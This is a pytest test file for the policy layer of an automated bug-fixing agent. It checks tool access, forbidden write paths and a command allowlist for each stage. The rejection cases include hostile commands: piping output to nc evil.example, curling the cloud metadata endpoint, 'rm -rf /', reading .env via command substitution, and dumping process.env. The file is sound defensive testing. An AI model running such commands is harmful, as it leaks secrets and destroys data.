import pytest

from nightshift.policy import (
    ChangeSet,
    PolicyViolation,
    Stage,
    check_command,
    check_tool,
    check_write,
)

# ---- tools -----------------------------------------------------------------


def test_investigate_cannot_write():
    with pytest.raises(PolicyViolation):
        check_tool(Stage.INVESTIGATE, "write_file")


def test_gatekeeper_has_no_tools():
    with pytest.raises(PolicyViolation):
        check_tool(Stage.GATEKEEPER, "read_file")


def test_fix_can_read_and_write():
    check_tool(Stage.FIX, "read_file")
    check_tool(Stage.FIX, "write_file")


# ---- writes ----------------------------------------------------------------


@pytest.mark.parametrize(
    "path",
    [
        ".env",
        ".env.local",
        "apps/web/.env.production",
        ".github/workflows/ci.yml",
        ".git/config",
        "package-lock.json",
        "pnpm-lock.yaml",
        "supabase/migrations/20260101_init.sql",
        "vercel.json",
        "certs/server.pem",
        "node_modules/react/index.js",
    ],
)
def test_forbidden_paths_rejected_for_fix(path):
    with pytest.raises(PolicyViolation):
        check_write(Stage.FIX, path)


@pytest.mark.parametrize("path", ["../outside.ts", "/etc/passwd", "C:/Windows/x", "src/../../x.ts", "", "a\x00b"])
def test_path_escapes_rejected(path):
    with pytest.raises(PolicyViolation):
        check_write(Stage.FIX, path)


def test_fix_may_edit_source():
    assert check_write(Stage.FIX, "lib/billing.ts") == "lib/billing.ts"
    assert check_write(Stage.FIX, "./app/checkout/page.tsx") == "app/checkout/page.tsx"


@pytest.mark.parametrize(
    "path",
    ["lib/billing.test.ts", "src/__tests__/a.ts", "tests/unit/a.ts", "__nightshift__/repro.test.ts"],
)
def test_fix_may_not_edit_tests(path):
    """Prevents 'fixing' a bug by weakening or deleting its test."""
    with pytest.raises(PolicyViolation):
        check_write(Stage.FIX, path)


def test_reproduce_writes_only_in_its_own_dir():
    assert check_write(Stage.REPRODUCE, "__nightshift__/repro.test.ts") == "__nightshift__/repro.test.ts"
    with pytest.raises(PolicyViolation):
        check_write(Stage.REPRODUCE, "lib/billing.ts")


def test_judge_and_verify_cannot_write():
    for stage in (Stage.JUDGE, Stage.VERIFY, Stage.INVESTIGATE):
        with pytest.raises(PolicyViolation):
            check_write(stage, "lib/a.ts")


def test_changeset_limits_number_of_files():
    cs = ChangeSet(Stage.FIX)
    for i in range(5):
        cs.record_write(f"lib/f{i}.ts")
    cs.record_write("lib/f0.ts")  # re-writing an already changed file is fine
    with pytest.raises(PolicyViolation):
        cs.record_write("lib/f5.ts")


# ---- commands --------------------------------------------------------------


def test_allowed_commands_return_argv():
    assert check_command(Stage.VERIFY, "pnpm test -- lib/billing") == ["pnpm", "test", "--", "lib/billing"]
    assert check_command(Stage.FIX, "pnpm exec tsc --noEmit")[:3] == ["pnpm", "exec", "tsc"]
    assert check_command(Stage.INVESTIGATE, "git log -n 5 --oneline")[:2] == ["git", "log"]


@pytest.mark.parametrize(
    "cmd",
    [
        "pnpm test; curl http://169.254.169.254/latest/meta-data",
        "pnpm test && rm -rf /",
        "pnpm test | nc evil.example 9000",
        "pnpm test $(cat .env)",
        "pnpm test `whoami`",
        "pnpm test > /tmp/x",
        "curl https://example.com",
        'node -e "process.env"',
        "bash -c 'pnpm test'",
        "npm install left-pad",
    ],
)
def test_dangerous_or_unlisted_commands_rejected(cmd):
    with pytest.raises(PolicyViolation):
        check_command(Stage.FIX, cmd)


def test_investigate_cannot_run_tests_or_builds():
    with pytest.raises(PolicyViolation):
        check_command(Stage.INVESTIGATE, "pnpm build")


def test_reproduce_cannot_build():
    with pytest.raises(PolicyViolation):
        check_command(Stage.REPRODUCE, "pnpm build")
